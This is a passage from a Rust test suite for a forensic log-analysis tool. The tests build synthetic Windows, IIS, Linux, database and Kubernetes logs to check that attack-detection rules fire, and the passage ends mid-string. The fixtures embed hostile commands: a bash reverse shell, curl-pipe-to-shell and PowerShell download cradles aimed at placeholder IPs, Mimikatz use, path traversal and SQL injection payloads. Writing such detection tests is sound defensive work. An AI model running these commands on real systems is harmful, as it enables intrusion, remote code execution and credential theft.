2026-12-15 10:01:01 198.51.100.99 51001 10.10.1.5 443 HTTP/1.1 POST /api - 503 1 QueueFull DefaultAppPool\r\n\
2026-12-15 10:01:02 198.51.100.99 51002 10.10.1.5 443 HTTP/1.1 POST /api - 503 1 QueueFull DefaultAppPool\r\n\
2026-12-15 10:01:03 198.51.100.99 51003 10.10.1.5 443 HTTP/1.1 POST /api - 503 1 Connection_Abandoned_By_AppPool DefaultAppPool\r\n\
2026-12-15 10:01:04 198.51.100.99 51004 10.10.1.5 443 HTTP/1.1 POST /api - 503 1 AppOffline DefaultAppPool\r\n\
2026-12-15 10:01:05 198.51.100.99 51005 10.10.1.5 443 HTTP/1.1 POST /api - 503 1 QueueFull DefaultAppPool\r\n";
    fs::write(dir.join("httperr1.log"), httperr).map_err(|e| e.to_string())?;

    // 3. Reverse-proxy IIS W3C log with sc-substatus, sc-win32-status, sc-bytes, cs-bytes, time-taken, X-Forwarded-For
    let iis_proxy = "\
#Software: Microsoft Internet Information Services 10.0\r\n\
#Version: 1.0\r\n\
#Fields: date time s-computername cs-method cs-uri-stem cs-uri-query c-ip cs-username cs(User-Agent) sc-status sc-substatus sc-win32-status sc-bytes cs-bytes time-taken X-Forwarded-For\r\n\
2026-12-15 11:00:00 WEB01 GET /default.aspx - 10.0.0.254 - Mozilla/5.0 200 0 0 42000 512 45 203.0.113.10\r\n\
2026-12-15 11:00:05 WEB01 POST /upload.ashx - 10.0.0.254 - curl/8.0 200 0 0 1200 250000 9500 203.0.113.77\r\n\
2026-12-15 11:00:10 WEB01 GET /export/db_dump.zip - 10.0.0.254 - curl/8.0 200 0 64 5500000 400 12400 203.0.113.77\r\n\
2026-12-15 11:00:15 WEB01 POST /admin/login.aspx - 10.0.0.254 corp\\admin python-requests 401 1 1326 600 350 120 203.0.113.77\r\n";
    fs::write(dir.join("u_ex261215.log"), iis_proxy).map_err(|e| e.to_string())?;

    // 4. Korean Windows Event Viewer CSV encoded in CP949 (KS X 1001 ANSI without BOM!) + Korean 오후 timestamp
    // Verify pure-Rust CP949 decoder cleanly decodes `수준,날짜 및 시간,원본,이벤트 ID,작업 범주,Message` & `오후`
    let mut ko_cp949_bytes: Vec<u8> = Vec::new();
    // "수준,날짜 및 시간,원본,이벤트 ID,작업 범주,Message\r\n" in CP949
    ko_cp949_bytes.extend_from_slice(&[
        0xBC, 0xF6, 0xC1, 0xD8, b',', // 수준,
        0xB3, 0xAF, 0xC2, 0xA5, b' ', 0xB9, 0xD7, b' ', 0xBD, 0xC3, 0xB0, 0xA3, b',', // 날짜 및 시간,
        0xBF, 0xF8, 0xBA, 0xBB, b',', // 원본,
        0xC0, 0xCC, 0xBA, 0xA5, 0xC6, 0xAE, b' ', b'I', b'D', b',', // 이벤트 ID,
        0xC0, 0xDB, 0xBE, 0xF7, b' ', 0xB9, 0xFC, 0xC1, 0xD6, b',', // 작업 범주,
    ]);
    ko_cp949_bytes.extend_from_slice(b"Message\r\n");
    // "경고,2026-12-15 오후 2:22:10,Microsoft-Windows-Security-Auditing,4663,FileSystem,\"\\Device\\HarddiskVolumeShadowCopy1\\Windows\\NTDS\\NTDS.dit\"\r\n"
    ko_cp949_bytes.extend_from_slice(&[0xB0, 0xE6, 0xB0, 0xED, b',']); // 경고,
    ko_cp949_bytes.extend_from_slice(b"2026-12-15 ");
    ko_cp949_bytes.extend_from_slice(&[0xBF, 0xC0, 0xC8, 0xC4]); // 오후
    ko_cp949_bytes.extend_from_slice(
        br#" 2:22:10,Microsoft-Windows-Security-Auditing,4663,FileSystem,"\Device\HarddiskVolumeShadowCopy1\Windows\NTDS\NTDS.dit""#,
    );
    ko_cp949_bytes.extend_from_slice(b"\r\n");
    fs::write(dir.join("ko_events_cp949.csv"), &ko_cp949_bytes).map_err(|e| e.to_string())?;

    // 5. Advanced Credential Theft + AD/DC Access Pattern EVTX
    let base_ts = parse_flexible_timestamp_ms("2026-12-15T12:00:00Z")
        .ok_or_else(|| String::from("bad base_ts"))?;
    let evtx = build_synthetic_evtx(&[
        // Golden Ticket / S4U Delegation (4769 RC4 + TransitedServices)
        (
            2001,
            base_ts,
            4769,
            "Security",
            "Microsoft-Windows-Security-Auditing",
            "DC01.corp.local",
            &[
                ("TargetUserName", "Administrator"),
                ("ServiceName", "krbtgt"),
                ("TicketEncryptionType", "0x17"),
                ("TransitedServices", "cifs/EXCH01.corp.local"),
                ("IpAddress", "::ffff:10.10.2.50"),
            ],
        ),
        // Domain DPAPI Backup Key (4692)
        (
            2002,
            base_ts + 60_000,
            4692,
            "Security",
            "Microsoft-Windows-Security-Auditing",
            "DC01.corp.local",
            &[
                ("SubjectUserName", "corp\\attacker_op"),
                ("IpAddress", "10.10.2.50"),
            ],
        ),
        // NTLMv1 downgrade + Service Account Interactive RDP logon on DC01
        (
            2003,
            base_ts + 120_000,
            4624,
            "Security",
            "Microsoft-Windows-Security-Auditing",
            "DC01.corp.local",
            &[
                ("TargetDomainName", "CORP"),
                ("TargetUserName", "svc_sql"),
                ("LogonType", "10"),
                ("AuthenticationPackageName", "NTLM"),
                ("LmPackageName", "NTLM V1"),
                ("IpAddress", "10.10.2.50"),
                ("WorkstationName", "JUMP-COMPROMISED"),
            ],
        ),
        // PetitPotam Coercion RPC pipe (`\pipe\efsrpc`)
        (
            2004,
            base_ts + 180_000,
            5145,
            "Security",
            "Microsoft-Windows-Security-Auditing",
            "DC01.corp.local",
            &[
                ("SubjectUserName", "corp\\lowpriv"),
                ("IpAddress", "10.10.2.50"),
                ("ShareName", r"\\*\IPC$"),
                ("RelativeTargetName", "efsrpc"),
            ],
        ),
        // RDP 1149 UserData Param1/Param2/Param3 mapping verification
        (
            2005,
            base_ts + 240_000,
            1149,
            "Microsoft-Windows-TerminalServices-RemoteConnectionManager/Operational",
            "Microsoft-Windows-TerminalServices-RemoteConnectionManager",
            "DC01.corp.local",
            &[
                ("Param1", "domain_admin"),
                ("Param2", "CORP"),
                ("Param3", "198.51.100.200"),
            ],
        ),
        // Multi-host Fan-out across 4 distinct servers by same actor
        (2006, base_ts + 300_000, 4624, "Security", "Microsoft-Windows-Security-Auditing", "APP01", &[("TargetUserName", "lateral_op"), ("LogonType", "3"), ("IpAddress", "10.10.2.50")]),
        (2007, base_ts + 310_000, 4624, "Security", "Microsoft-Windows-Security-Auditing", "APP02", &[("TargetUserName", "lateral_op"), ("LogonType", "3"), ("IpAddress", "10.10.2.50")]),
        (2008, base_ts + 320_000, 4624, "Security", "Microsoft-Windows-Security-Auditing", "APP03", &[("TargetUserName", "lateral_op"), ("LogonType", "3"), ("IpAddress", "10.10.2.50")]),
        (2009, base_ts + 330_000, 4624, "Security", "Microsoft-Windows-Security-Auditing", "APP04", &[("TargetUserName", "lateral_op"), ("LogonType", "3"), ("IpAddress", "10.10.2.50")]),
    ]);
    fs::write(dir.join("ad_deep.evtx"), &evtx).map_err(|e| e.to_string())?;

    let report = run_onprem_analysis(&AnalyzeOptions {
        inputs: vec![dir.clone()],
        tz_offset_min: 540,
        tz_label: String::from("KST (+09:00)"),
        max_timeline_rows: 1000,
        quiet: true,
        ..AnalyzeOptions::default()
    })?;

    // Verify HTTPERR stats & alerts
    assert_eq!(report.httperr_stats.total_errors, 10);
    assert_eq!(report.httperr_stats.malformed_probe_count, 5);
    assert_eq!(report.httperr_stats.app_pool_drop_count, 5);

    // Verify IIS IISHC operational stats & X-Forwarded-For proxy promotion
    assert_eq!(report.web_stats.total_requests, 4);
    assert_eq!(report.web_stats.total_auth_failures, 1);
    assert_eq!(report.web_stats.max_time_taken_ms, 12_400);
    assert!(
        report.web_stats.top_client_ips.iter().any(|ip| ip.client_ip == "203.0.113.77"),
        "X-Forwarded-For public IP must be promoted over proxy c-ip 10.0.0.254"
    );
    assert!(
        !report.web_stats.top_large_downloads.is_empty() && !report.web_stats.top_large_uploads.is_empty(),
        "large download (5.5MB) and upload (250KB) must be captured"
    );
    assert!(
        report.file_coverage.iter().any(|f| f.proxy_header_detected),
        "FileCoverage must flag X-Forwarded-For proxy header presence"
    );

    // Verify all new AD / Credential Theft / HTTPERR rules fired
    let rules: Vec<&str> = report.rule_summaries.iter().map(|r| r.rule_id.as_str()).collect();
    for expected in [
        "HTTPERR-EXPLOIT-001",
        "HTTPERR-APPPOOL-003",
        "AD-GOLDEN-TICKET-020",
        "AD-DPAPI-017",
        "AD-NTLMV1-021",
        "AD-SVC-INTERACTIVE-013",
        "AD-DC-ACCESS-012",
        "AD-COERCION-016",
        "AD-FANOUT-014",
        "AD-SHADOWCOPY-019",
    ] {
        assert!(rules.contains(&expected), "missing rule `{expected}` in {rules:?}");
    }

    // Verify Detailed Attack Attribution contains When(KST), Who, From->To, Method, Outcome
    assert!(!report.attack_attributions.is_empty());
    assert!(
        report.attack_attributions.iter().any(|a| {
            a.timestamp_display.contains("+09:00")
                && a.target_server == "DC01.corp.local"
                && a.source_ip == "10.10.2.50"
        }),
        "AttackAttribution must populate KST timestamp, source_ip, and target_server"
    );

    // Verify Granular Masking: IpOnly hides IPs while keeping account names visible
    let ip_masked = render_onprem_xlsx_bytes(
        &report,
        &XlsxReportOptions {
            locale: WorkbookLocale::Ko,
            mask_scope: MaskScope::IpOnly,
            max_timeline_rows: 500,
            scope_label: None,
        },
    )?;
    let ip_xml: String = extract_zip_entries(&ip_masked.bytes)?.into_values().collect();
    assert!(ip_xml.contains("svc_sql"), "IpOnly masking must preserve account names");
    assert!(ip_xml.contains("IP-"), "IpOnly masking must emit IP- pseudonym tokens");

    // Verify Granular Masking: AccountOnly hides accounts while keeping IPs visible
    let acct_masked = render_onprem_xlsx_bytes(
        &report,
        &XlsxReportOptions {
            locale: WorkbookLocale::Ko,
            mask_scope: MaskScope::AccountOnly,
            max_timeline_rows: 500,
            scope_label: None,
        },
    )?;
    let acct_xml: String = extract_zip_entries(&acct_masked.bytes)?.into_values().collect();
    assert!(acct_xml.contains("203.0.113.77"), "AccountOnly masking must preserve raw IPs");
    assert!(acct_xml.contains("USER-"), "AccountOnly masking must emit USER- pseudonym tokens");

    let _ = fs::remove_dir_all(&dir);
    Ok(())
}

#[test]
fn v3_fdai_241_signatures_multi_os_geoip_ioc_zero_crash_and_checklist_end_to_end(
) -> Result<(), String> {
    use fdai_log_win::xlsx_report::{render_onprem_xlsx_bytes, XlsxReportOptions};
    let dir = std::env::temp_dir().join(format!(
        "fdai-log-win-v3-full-{}",
        std::process::id()
    ));
    let _ = fs::remove_dir_all(&dir);
    let logs_dir = dir.join("logs");
    fs::create_dir_all(&logs_dir).map_err(|e| e.to_string())?;

    // 1. Corrupted .zip file MUST be safely skipped without halting analysis (Zero-Crash guarantee)
    fs::write(logs_dir.join("corrupted_archive.zip"), b"PK\x03\x04BROKEN_ZIP_PAYLOAD")
        .map_err(|e| e.to_string())?;

    // 2. IIS W3C with double-encoded path traversal (%252e%252e%252f -> FDAI OWASP CRS rule, previously blocked by 20-keyword filter!),
    //    SharePoint ToolPane.aspx, /.env 200 OK leak, and Impossible Travel across KR (1.208.1.10) -> US (8.8.4.4)
    let iis_log = concat!(
        "#Software: Microsoft Internet Information Services 10.0\n",
        "#Fields: date time s-ip cs-method cs-uri-stem cs-uri-query cs-username c-ip cs(User-Agent) sc-status sc-bytes cs-bytes time-taken\n",
        "2026-12-15 02:00:00 10.0.0.10 GET /download/%252e%252e%252f%252e%252e%252fetc/passwd - alice 1.208.1.10 Mozilla/5.0 200 4096 120 15\n",
        "2026-12-15 02:05:00 10.0.0.10 POST /_layouts/15/ToolPane.aspx DisplayMode=Edit alice 8.8.4.4 Mozilla/5.0 200 1024 800 30\n",
        "2026-12-15 02:06:00 10.0.0.10 GET /.env - - 198.51.100.88 curl/8.0 200 2048 90 8\n",
    );
    fs::write(logs_dir.join("u_ex261215.log"), iis_log).map_err(|e| e.to_string())?;

    // 3. Linux auth.log (SSH brute-force + breakthrough) & auditd (hex proctitle reverse shell)
    let mut auth_lines = String::new();
    for i in 0..11 {
        auth_lines.push_str(&format!(
            "Dec 15 02:10:{i:02} linweb01 sshd[4401]: Failed password for root from 203.0.113.99 port 51200 ssh2\n"
        ));
    }
    auth_lines.push_str(
        "Dec 15 02:10:20 linweb01 sshd[4402]: Accepted password for root from 203.0.113.99 port 51201 ssh2\n",
    );
    auth_lines.push_str(
        "Dec 15 02:11:00 esxi01 shell.log: esxcli vm process kill --type=force --world-id=12345\n",
    );
    fs::write(logs_dir.join("auth.log"), auth_lines).map_err(|e| e.to_string())?;

    // auditd hex proctitle for `bash -i >& /dev/tcp/198.51.100.9/4444`
    let rev_hex: String = b"bash -i >& /dev/tcp/198.51.100.9/4444"
        .iter()
        .map(|b| format!("{b:02x}"))
        .collect();
    let auditd_log = format!(
        "type=PROCTITLE msg=audit(1765764700.123:901): proctitle={rev_hex}\n"
    );
    fs::write(logs_dir.join("audit.log"), auditd_log).map_err(|e| e.to_string())?;

    // 4. Database Audit / Error logs (MSSQL xp_cmdshell + Postgres COPY FROM PROGRAM + Redis SLAVEOF)
    let db_log = concat!(
        "2026-12-15 02:12:00.00 spid52 Configuration option 'xp_cmdshell' changed from 0 to 1.\n",
        "2026-12-15 02:12:10 UTC [1024] STATEMENT: COPY t FROM PROGRAM 'curl http://198.51.100.9/p.sh | sh';\n",
        "2026-12-15 02:12:20 redis-server: SLAVEOF 198.51.100.9 6379\n",
    );
    fs::write(logs_dir.join("db_errorlog.log"), db_log).map_err(|e| e.to_string())?;

    // 5. Kubernetes Audit JSON (pods/exec)
    let k8s_json = r#"{"apiVersion":"audit.k8s.io/v1","kind":"Event","verb":"create","requestURI":"/api/v1/namespaces/prod/pods/web-0/exec","user":{"username":"rogue-sa"},"sourceIPs":["10.20.0.5"],"objectRef":{"namespace":"prod","resource":"pods","name":"web-0"},"responseStatus":{"code":101}}"#;
    fs::write(logs_dir.join("k8s_audit.jsonl"), format!("{k8s_json}\n"))
        .map_err(|e| e.to_string())?;

    // 6. Windows Event XML with PowerShell UTF-16LE Base64 encoded payload
    let ps_cmd_utf16: Vec<u8> = "Invoke-Expression http://198.51.100.9/c2.ps1"
        .encode_utf16()
        .flat_map(u16::to_le_bytes)
        .collect();
    let ps_b64 = simple_b64_encode(&ps_cmd_utf16);
    let win_xml = format!(
        r#"<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System><Provider Name="Microsoft-Windows-Security-Auditing"/><EventID>4688</EventID><EventRecordID>9001</EventRecordID><TimeCreated SystemTime="2026-12-15T02:13:00.000Z"/><Channel>Security</Channel><Computer>APP09.corp.local</Computer></System><EventData><Data Name="SubjectUserName">CORP\ops</Data><Data Name="NewProcessName">C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe</Data><Data Name="CommandLine">powershell.exe -nop -w hidden -enc {ps_b64}</Data></EventData></Event>"#
    );
    fs::write(logs_dir.join("ps_b64.xml"), format!("{win_xml}\n")).map_err(|e| e.to_string())?;

    // 7. Offline IoC list
    let ioc_path = dir.join("ioc.txt");
    fs::write(&ioc_path, "# Confirmed attacker IP\n198.51.100.88\n").map_err(|e| e.to_string())?;

    // Verify auto-discovery helper ignores non-log binaries/reports and discovers real logs
    fs::write(logs_dir.join("fdai-log-win.exe"), b"MZ").map_err(|e| e.to_string())?;
    let discovered = fdai_log_win::reader::discover_logs_in_dir(&logs_dir);
    assert!(
        discovered.len() >= 6 && !discovered.iter().any(|p| p.ends_with("fdai-log-win.exe")),
        "auto-discovery must find real logs while excluding fdai-log-win.exe"
    );
    assert_eq!(
        fdai_log_win::normalize_pasted_path("  \"C:\\Logs\\Incident\"  "),
        "C:\\Logs\\Incident"
    );

    let report = run_onprem_analysis(&AnalyzeOptions {
        inputs: vec![logs_dir.clone()],
        ioc_file: Some(ioc_path),
        tz_offset_min: 540,
        tz_label: String::from("+09:00"),
        quiet: true,
        ..AnalyzeOptions::default()
    })?;

    assert_eq!(report.schema, "fdai.log_win_dfir.v4");
    assert_eq!(
        report.skipped_files_count, 1,
        "corrupted.zip must be safely skipped without halting the run"
    );
    assert!(
        report.file_coverage.iter().all(|f| f.sha256_hex.len() == 64),
        "SHA-256 Chain-of-Custody must be computed for every scanned file"
    );

    let rules: Vec<&str> = report
        .rule_summaries
        .iter()
        .map(|r| r.rule_id.as_str())
        .collect();
    assert!(
        rules.iter().any(|r| r.starts_with("OWASP-CRS-")),
        "double-encoded traversal must trigger real FDAI OWASP-CRS-* signature ID, got: {rules:?}"
    );
    for expected in [
        "WEB-SHAREPOINT-EXPLOIT-003",
        "WEB-SENSITIVE-200-EXFIL-004",
        "LIN-SSH-BRUTE-001",
        "LIN-SSH-BREACH-002",
        "LIN-REVSHELL-009",
        "INFRA-VIRT-VM-KILL-001",
        "DB-MSSQL-XPCMDSHELL-002",
        "DB-POSTGRES-RCE-004",
        "DB-REDIS-RCE-007",
        "K8S-CLUSTER-ABUSE-001",
        "IOC-OFFLINE-MATCH-001",
        "WIN-PS-DECODED-001",
    ] {
        assert!(rules.contains(&expected), "missing rule `{expected}` in {rules:?}");
    }

    assert!(
        report
            .geo_anomalies
            .iter()
            .any(|g| g.anomaly_type == "impossible_travel" && g.actor == "alice"),
        "expected Impossible Travel geo anomaly for alice (KR -> US)"
    );
    assert!(!report.choke_points.is_empty(), "choke points must be ranked");
    assert!(
        report.inspection_checklist.len() >= 300,
        "inspection checklist must list all 241 FDAI signatures + on-prem rules + engines, got {}",
        report.inspection_checklist.len()
    );

    let rendered = render_onprem_xlsx_bytes(&report, &XlsxReportOptions::default())?;
    let entries = extract_zip_entries(&rendered.bytes)?;
    let wb_xml = entries
        .get("xl/workbook.xml")
        .ok_or_else(|| String::from("missing xl/workbook.xml"))?;
    for tab in [
        "00_침해분석요약",
        "긴급차단_병목",
        "GeoIP_비시그니처이상",
        "검사_체크리스트",
        "증거_파일현황",
    ] {
        assert!(wb_xml.contains(tab), "missing v3 tab `{tab}` in {wb_xml}");
    }

    let _ = fs::remove_dir_all(&dir);
    Ok(())
}

#[test]
fn v4_corroboration_missing_logs_multi_round_merge_storyline_iocs_and_artifacts() -> Result<(), String> {
    use fdai_contracts::xlsx_workbook::WorkbookLocale;
    use fdai_log_win::collector_script::render_windows_collector_ps1;
    use fdai_log_win::text_reports::{render_ioc_csv, render_terminal_summary};
    use fdai_log_win::xlsx_report::{render_onprem_xlsx_bytes, XlsxReportOptions};
    use fdai_log_win::{merge_unique_paths, parse_multi_input_paths};

    // 1. Multi-path input parser & deduplicating merge
    let parsed_semi = parse_multi_input_paths(r#" "C:\Case 1\Web" ; "C:\Case 1\AD" "#);
    assert_eq!(parsed_semi.len(), 2);
    let parsed_dnd = parse_multi_input_paths(r#""C:\Case 1\Web" "C:\Case 1\DC01""#);
    assert_eq!(parsed_dnd.len(), 2);

    let dir_r1 = make_temp_dir("v4-round1-web")?;
    let dir_r2 = make_temp_dir("v4-round2-extra")?;

    // 2. Round 1: ONLY IIS web attack logs on WEB01 (no Security.evtx / Sysmon / PowerShell / HTTPERR)
    let iis_r1 = "\
#Software: Microsoft Internet Information Services 10.0\r\n\
#Version: 1.0\r\n\
#Fields: date time s-computername cs-method cs-uri-stem cs-uri-query c-ip cs-username cs(User-Agent) sc-status sc-substatus sc-win32-status sc-bytes cs-bytes time-taken\r\n\
2026-12-16 01:10:00 WEB01 POST /aspnet_client/system_web/shell.aspx cmd=whoami 198.51.100.77 - curl/8.0 200 0 0 1240 420 520\r\n\
2026-12-16 01:10:05 WEB01 GET /api/search q=1%20UNION%20SELECT%20@@version-- 198.51.100.77 - sqlmap/1.8 500 0 0 420 200 180\r\n";
    fs::write(dir_r1.join("u_ex261216.log"), iis_r1).map_err(|e| e.to_string())?;

    let mut inputs = vec![dir_r1.clone()];
    let report1 = run_onprem_analysis(&AnalyzeOptions {
        inputs: inputs.clone(),
        analysis_round: 1,
        quiet: true,
        ..AnalyzeOptions::default()
    })?;

    assert_eq!(report1.schema, "fdai.log_win_dfir.v4");
    assert_eq!(report1.analysis_round, 1);
    assert!(
        report1
            .missing_log_requests
            .iter()
            .any(|r| r.gap_id == "GAP-REQ-WEB-TO-HOST" && r.priority == "CRITICAL"),
        "Round 1 must request missing Security/Sysmon/PowerShell host logs when web attack is detected: {:?}",
        report1.missing_log_requests
    );
    assert!(
        report1
            .missing_log_requests
            .iter()
            .any(|r| r.gap_id == "GAP-REQ-IIS-HTTPERR"),
        "Round 1 must request missing HTTPERR logs when IIS 5xx/web attacks exist"
    );
    assert!(
        !report1.incident_storylines.is_empty(),
        "Round 1 must reconstruct at least one incident storyline"
    );
    assert!(
        report1
            .extracted_iocs
            .iter()
            .any(|i| i.ioc_type == "IP" && i.value == "198.51.100.77"),
        "Round 1 must extract attacker external IP 198.51.100.77 as IoC"
    );

    // Collector script & terminal summary check
    let ps1 = render_windows_collector_ps1(&report1);
    assert!(ps1.contains("wevtutil epl") && ps1.contains("SHA256_MANIFEST.txt"));
    let term_summary = render_terminal_summary(&report1, WorkbookLocale::Ko);
    assert!(term_summary.contains("교차 검증에 필요한 추가 로그 요청"));

    // Verify Excel workbook contains v4 data-driven sheets and omits empty unrelated sheets
    let xlsx1 = render_onprem_xlsx_bytes(&report1, &XlsxReportOptions::default())?;
    let entries1 = extract_zip_entries(&xlsx1.bytes)?;
    let wb1 = entries1
        .get("xl/workbook.xml")
        .ok_or_else(|| String::from("missing xl/workbook.xml"))?;
    for expected_tab in [
        "00_침해분석요약",
        "공격_스토리라인",
        "추가로그_요청",
        "추출_IoC_차단목록",
        "검사_체크리스트",
        "증거_파일현황",
    ] {
        assert!(wb1.contains(expected_tab), "missing v4 tab `{expected_tab}` in {wb1}");
    }
    assert!(
        !wb1.contains("HTTPERR_오류분석"),
        "empty HTTPERR sheet must NOT be created when no HTTPERR logs were supplied"
    );

    // 3. Round 2: Operator supplies newly collected extra logs (Security + Sysmon + PS History + pfirewall + netstat)
    let base_ts = parse_flexible_timestamp_ms("2026-12-16T01:10:00Z")
        .ok_or_else(|| String::from("invalid test timestamp"))?;
    let extra_evtx = build_synthetic_evtx(&[
        (
            3001,
            base_ts + 2_000,
            4688,
            "Security",
            "Microsoft-Windows-Security-Auditing",
            "WEB01",
            &[
                ("SubjectUserName", "iis_apppool"),
                ("ParentProcessName", r"C:\Windows\System32\inetsrv\w3wp.exe"),
                ("NewProcessName", r"C:\Windows\System32\cmd.exe"),
                ("CommandLine", r"cmd.exe /c whoami & nltest /domain_trusts"),
            ],
        ),
        (
            3002,
            base_ts + 3_000,
            1,
            "Microsoft-Windows-Sysmon/Operational",
            "Microsoft-Windows-Sysmon",
            "WEB01",
            &[
                ("ParentImage", r"C:\Windows\System32\inetsrv\w3wp.exe"),
                ("Image", r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"),
                ("CommandLine", "powershell.exe -nop -w hidden -c IEX(New-Object Net.WebClient).DownloadString('http://198.51.100.77/p.ps1')"),
                ("User", "WEB01\\iis_apppool"),
            ],
        ),
    ]);
    fs::write(dir_r2.join("Security_and_Sysmon.evtx"), &extra_evtx).map_err(|e| e.to_string())?;

    let pfirewall = "\
#Version: 1.5\r\n\
#Fields: date time action protocol src-ip dst-ip src-port dst-port size tcpflags tcpsyn tcpack tcpwin icmptype icmpcode info path\r\n\
2026-12-16 01:10:10 ALLOW TCP 10.10.1.5 198.51.100.77 51200 4444 52 - - - - - - - SEND\r\n";
    fs::write(dir_r2.join("pfirewall.log"), pfirewall).map_err(|e| e.to_string())?;

    let ps_hist = "Invoke-Mimikatz -DumpCreds\r\nnet group \"Domain Admins\" /domain\r\n";
    fs::write(dir_r2.join("admin_ConsoleHost_history.txt"), ps_hist).map_err(|e| e.to_string())?;

    let netstat = "  TCP    10.10.1.5:51200        198.51.100.77:4444     ESTABLISHED     4312\r\n";
    fs::write(dir_r2.join("netstat_ano.txt"), netstat).map_err(|e| e.to_string())?;

    let added = merge_unique_paths(&mut inputs, vec![dir_r2.clone(), dir_r1.clone()]);
    assert_eq!(added, 1, "merge_unique_paths must deduplicate existing paths");

    let report2 = run_onprem_analysis(&AnalyzeOptions {
        inputs,
        analysis_round: 2,
        quiet: true,
        ..AnalyzeOptions::default()
    })?;

    assert_eq!(report2.analysis_round, 2);
    assert!(
        !report2
            .missing_log_requests
            .iter()
            .any(|r| r.gap_id == "GAP-REQ-WEB-TO-HOST"),
        "Round 2 must clear GAP-REQ-WEB-TO-HOST once Security/Sysmon/PS logs are merged: {:?}",
        report2.missing_log_requests
    );
    let r2_rules: Vec<&str> = report2
        .rule_summaries
        .iter()
        .map(|r| r.rule_id.as_str())
        .collect();
    assert!(
        r2_rules.contains(&"NET-SUSPICIOUS-C2-PORT-003"),
        "pfirewall/netstat C2 port 4444 must be detected in Round 2: {r2_rules:?}"
    );
    let ioc_csv = render_ioc_csv(&report2, WorkbookLocale::Ko);
    assert!(ioc_csv.contains("198.51.100.77") && ioc_csv.contains("ioc_type,value,severity"));

    let _ = fs::remove_dir_all(&dir_r1);
    let _ = fs::remove_dir_all(&dir_r2);
    Ok(())
}

#[test]
fn normal_public_web_log_zero_false_positives_and_true_positives_preserved() -> Result<(), String> {
    let dir = std::env::temp_dir().join("fdai_log_win_web_precision_test");
    let _ = fs::remove_dir_all(&dir);
    fs::create_dir_all(&dir).map_err(|e| e.to_string())?;

    // 1. Clean public IIS 7.5 log (no cs(Referer) column):
    //    - `*one.aspx` business pages (`find-pw-sampleone.aspx`, `EventZone.aspx`)
    //    - public page GET with `Go-http-client/1.1`
    //    - internal `/24` SOAP `.asmx` POST x6 & normal form POST x6 without cs(Referer) column
    //    - slow (6.5s) benign query x6 without SQL metacharacters
    let mut clean_log = String::from(
        "#Software: Microsoft Internet Information Services 7.5\n\
         #Version: 1.0\n\
         #Fields: date time s-ip cs-method cs-uri-stem cs-uri-query s-port cs-username c-ip cs(User-Agent) sc-status sc-substatus sc-win32-status sc-bytes cs-bytes time-taken\n\
         2026-12-15 01:00:00 198.51.100.20 GET /account/login/find-pw-sampleone.aspx - 80 - 203.0.113.10 Mozilla/5.0 200 0 0 4096 200 12\n\
         2026-12-15 01:00:01 198.51.100.20 GET /events/EventZone.aspx - 80 - 203.0.113.11 Mozilla/5.0+(compatible;+bingbot/2.0) 302 0 0 512 180 8\n\
         2026-12-15 01:00:02 198.51.100.20 GET /news/detail-view.aspx - 80 - 203.0.113.12 Go-http-client/1.1 200 0 0 8192 150 15\n",
    );
    for i in 0..6 {
        clean_log.push_str(&format!(
            "2026-12-15 01:01:0{i} 198.51.100.20 POST /services/Booking.asmx - 80 - 198.51.100.15 Mozilla/4.0 200 0 0 1024 400 20\n"
        ));
        clean_log.push_str(&format!(
            "2026-12-15 01:02:0{i} 198.51.100.20 POST /user/popup/send-code.aspx - 80 - 203.0.113.13 Mozilla/5.0 200 0 0 512 300 25\n"
        ));
        clean_log.push_str(&format!(
            "2026-12-15 01:03:0{i} 198.51.100.20 GET /catalog/items.aspx category=10&page=2 80 - 203.0.113.14 Mozilla/5.0 200 0 0 4096 200 6500\n"
        ));
    }
    let clean_path = dir.join("u_ex_clean.log");
    fs::write(&clean_path, &clean_log).map_err(|e| e.to_string())?;

    let clean_report = run_onprem_analysis(&AnalyzeOptions {
        inputs: vec![clean_path],
        quiet: true,
        ..AnalyzeOptions::default()
    })?;
    assert_eq!(
        clean_report.verdict,
        BreachVerdict::NoMajorIndicators,
        "clean public web log must not raise false alarms, findings={:?}",
        clean_report.findings
    );
    assert!(
        clean_report.findings.is_empty(),
        "expected 0 false positives on clean IIS log, got: {:?}",
        clean_report
            .findings
            .iter()
            .map(|f| (&f.rule_id, &f.target))
            .collect::<Vec<_>>()
    );

    // 2. Append HTTP 302 redirected external SQLi probe -> MUST be detected as Medium (not Critical/LikelyCompromised)
    let mut probe_log = clean_log.clone();
    for i in 0..4 {
        probe_log.push_str(&format!(
            "2026-12-15 01:10:0{i} 198.51.100.20 GET /catalog/Default.aspx itemId=10';declare%20@b%20cursor;select%20DB_NAME()%20union%20select%201-- 80 - 203.0.113.99 Mozilla/5.0 302 0 0 320 400 18\n"
        ));
    }
    let probe_path = dir.join("u_ex_probe302.log");
    fs::write(&probe_path, &probe_log).map_err(|e| e.to_string())?;
    let probe_report = run_onprem_analysis(&AnalyzeOptions {
        inputs: vec![probe_path],
        quiet: true,
        ..AnalyzeOptions::default()
    })?;
    assert_eq!(probe_report.critical_count, 0, "HTTP 302 SQLi probe must not inflate CRITICAL count");
    assert_eq!(probe_report.verdict, BreachVerdict::SuspiciousActivity);
    assert!(
        probe_report
            .findings
            .iter()
            .any(|f| f.rule_id == "OWASP-CRS-942100"
                && f.severity == Severity::Medium
                && f.outcome.contains("Redirected / Unconfirmed (HTTP 302)")),
        "HTTP 302 SQLi probe must be recorded as Medium + Redirected: {:?}",
        probe_report.findings
    );

    // 3. True positives MUST still trigger accurately:
    //    - exact filename `/owa/auth/one.aspx` (HTTP 200) -> EXCH-WEBSHELL-004 CRITICAL
    //    - Referer-less POST 200 to `/uploads/hidden.aspx` when `cs(Referer)` column IS present -> WEB-BEHAVIORAL-WEBSHELL-007 HIGH
    //    - time-based Blind SQLi with SQL markers (`%27` / `SLEEP(`) x5 -> WEB-BLIND-SQLI-TIMING-006 HIGH
    //    - SQLi receiving HTTP 200 -> OWASP-CRS-942100 CRITICAL
    let mut attack_log = String::from(
        "#Software: Microsoft Internet Information Services 10.0\n\
         #Fields: date time s-ip cs-method cs-uri-stem cs-uri-query c-ip cs(User-Agent) cs(Referer) sc-status time-taken\n\
         2026-12-15 02:00:00 10.0.0.5 GET /owa/auth/one.aspx - 203.0.113.55 Mozilla/5.0 - 200 12\n\
